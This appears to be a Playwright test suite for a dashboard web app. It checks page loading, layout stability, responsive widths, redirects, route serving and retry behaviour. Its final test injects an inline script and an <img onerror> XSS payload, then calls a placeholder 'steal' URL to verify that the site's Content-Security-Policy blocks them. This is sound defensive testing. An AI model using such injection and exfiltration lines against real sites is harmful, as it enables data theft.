// Every page opens signed in, shows its own content, makes no failing API
// call, fits both a phone and a laptop, and can be read and used by keyboard.
import { readFileSync } from 'node:fs';
import { test, expect } from '@playwright/test';
import { PAGES as pageList } from '../src/app/pageList.js';
import { API_URL, signIn, unreadable, watchProblems, PAGES } from './helpers.js';

// The app's own list, so a page cannot be added without being tested.
const paths = pageList.map((p) => p.path);

test('the page list covers the whole dashboard', () => {
  expect(paths.length).toBeGreaterThanOrEqual(30);
});

for (const path of paths) {
  test(`page ${path}`, async ({ page }) => {
    const problems = watchProblems(page);
    await signIn(page, PAGES);
    // Slow answers, as on a real connection, and a record of anything that moves.
    await page.route(`${API_URL}/**`, async (route) => {
      await new Promise((r) => { setTimeout(r, 400); });
      await route.continue().catch(() => {});
    });
    await page.addInitScript(() => {
      window.moved = [];
      new PerformanceObserver((list) => list.getEntries().forEach((e) => {
        const what = e.sources.map((x) => x.node?.className || x.node?.nodeName);
        // The spreadsheet component lays itself out in steps.
        if (!e.hadRecentInput && !what.every((name) => /luckysheet|fortune/.test(name))) window.moved.push({ by: e.value, what });
      })).observe({ type: 'layout-shift', buffered: true });
      // Where the title is, on every frame from the first.
      window.titleWas = new Set();
      const look = () => {
        const title = [...document.querySelectorAll('main h1')].find((x) => x.offsetHeight);
        if (title) { const { x, y } = title.getBoundingClientRect(); window.titleWas.add(`${Math.round(x)}, ${Math.round(y)}`); }
        requestAnimationFrame(look);
      };
      look();
    });
    await page.goto(path);
    const main = page.locator('main.dashboard-viewport');
    await expect(main.locator('h1')).toHaveCount(1);
    await page.waitForLoadState('networkidle');
    await expect(main.locator('.ui-skeleton')).toHaveCount(0);
    await expect(main.locator('h1'), 'one title').toHaveCount(1);
    const moved = await page.evaluate(() => window.moved);
    expect(moved.reduce((sum, m) => sum + m.by, 0), `moved while loading: ${JSON.stringify(moved)}`).toBeLessThan(0.005);
    expect(await page.evaluate(() => [...window.titleWas]), 'the title stays in one place').toHaveLength(1);
    await expect(main).not.toContainText('Page not found');
    expect((await main.innerText()).trim().length, 'page has content').toBeGreaterThan(40);

    for (const width of [1280, 1024, 375]) {
      await page.setViewportSize({ width, height: 800 });
      // Charts follow the new width a moment later.
      await expect.poll(() => page.evaluate(() => {
        const inside = document.querySelector('main.dashboard-viewport');
        return Math.max(document.documentElement.scrollWidth - window.innerWidth, inside.scrollWidth - inside.clientWidth);
      }), { message: `sideways scroll at ${width}px` }).toBeLessThanOrEqual(1);
      if (width !== 1024) expect(await unreadable(page), `readable at ${width}px`).toEqual([]);
    }
    expect(problems).toEqual([]);
  });
}

test('an unknown dashboard address says so instead of showing Today', async ({ page }) => {
  await signIn(page, PAGES);
  await page.goto('/dashboard/does-not-exist');
  await expect(page.getByRole('heading', { name: 'Page not found' })).toBeVisible();
  await page.getByRole('link', { name: 'Return to Today' }).click();
  await expect(page).toHaveURL(/\/dashboard$/);
});

for (const [path, text] of Object.entries({
  '/': /ledd?ger/i,
  '/login': 'Continue with Google',
  '/privacy': /privacy/i,
  '/terms': /terms/i,
})) {
  test(`public page ${path}`, async ({ page }) => {
    const problems = watchProblems(page);
    await page.goto(path);
    await expect(page.locator('body')).toContainText(text);
    await page.setViewportSize({ width: 375, height: 800 });
    const overflow = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);
    expect(overflow).toBeLessThanOrEqual(1);
    expect(problems).toEqual([]);
  });
}

test('pages behind sign-in send visitors away', async ({ page }) => {
  for (const path of ['/dashboard', '/dashboard/projects', '/dashboard/applications', '/recruiter', '/analytics']) {
    await page.goto(path);
    await expect(page).toHaveURL(/:\d+\/$/);
  }
});

test('a page file that does not download is tried again, then explained', async ({ page }) => {
  let failures = 1;
  await page.route(/PrivacyPolicy.*\.js/, (route) => (failures-- > 0 ? route.abort() : route.continue()));
  await page.goto('/privacy');
  await expect(page.getByRole('heading', { name: /Privacy policy/ }).first()).toBeVisible();

  await page.evaluate(() => sessionStorage.clear());
  failures = Infinity;
  await page.reload();
  await expect(page.getByRole('heading', { name: 'This page could not be opened' })).toBeVisible();
  await page.waitForTimeout(1000); // it does not keep reloading
  await expect(page.getByRole('alert')).toContainText('did not download');
  failures = 0;
  await page.getByRole('button', { name: 'Reload' }).click();
  await expect(page.getByRole('heading', { name: /Privacy policy/ }).first()).toBeVisible();
});

test('the host knows every address of the app, and says so when it does not', async ({ page, request }) => {
  const app = readFileSync(new URL('../src/App.jsx', import.meta.url), 'utf8');
  const routes = [...app.matchAll(/path="(\/[^"]+)"/g)].map(([, path]) => path).filter((path) => path !== '/dev/ui');
  const moved = [...app.match(/const MOVED = (.*)/)[1].matchAll(/'(\/[^']+)':/g)].map(([, path]) => path);
  expect(routes.length + moved.length).toBeGreaterThanOrEqual(13);
  for (const route of [...routes, ...moved]) {
    const optional = route.replace(/\/:\w+\?/, '').replace('/*', '');
    for (const path of [optional, route.replace(/:\w+\??/g, 'x').replace('*', 'x/y')]) {
      const answer = await request.get(path);
      expect(answer.status(), path).toBe(200);
      expect(await answer.text(), path).toContain('<div id="root"></div>');
    }
  }
  // A file from an older version must not come back as a page that calls itself fine.
  expect((await request.get('/assets/gone.js')).status()).toBe(404);
  expect((await page.goto('/no/such/page')).status()).toBe(404);
  await expect(page).toHaveURL('/');
  await expect(page.getByRole('heading', { level: 1 })).toBeVisible();
});

test('a script that somebody smuggles into a page does not run and cannot call home', async ({ page }) => {
  for (const path of ['/', '/login']) {
    const { headers } = await page.goto(path).then(async (answer) => ({ headers: await answer.allHeaders() }));
    expect(headers['content-security-policy']).toContain("frame-ancestors 'none'");
    expect(headers['content-security-policy']).not.toMatch(/script-src[^;]*unsafe/);
    expect(headers['x-content-type-options']).toBe('nosniff');
    // What the browser really does with it, not only what the header says.
    const got = await page.evaluate(async () => {
      const script = document.createElement('script');
      script.textContent = 'window.smuggled = true';
      document.body.append(script);
      const holder = document.createElement('div');
      holder.innerHTML = '<img src="data:," onerror="window.smuggled = true">';
      document.body.append(holder);
      const blocked = new Promise((resolve) => { document.addEventListener('securitypolicyviolation', (e) => e.effectiveDirective === 'connect-src' && resolve(e.blockedURI)); });
      fetch('https://example.invalid/steal').catch(() => {});
      return { blocked: await blocked, ran: !!window.smuggled, ours: typeof window.applyAppearance };
    });
    expect(got).toEqual({ blocked: 'https://example.invalid/steal', ran: false, ours: 'function' });
  }
});
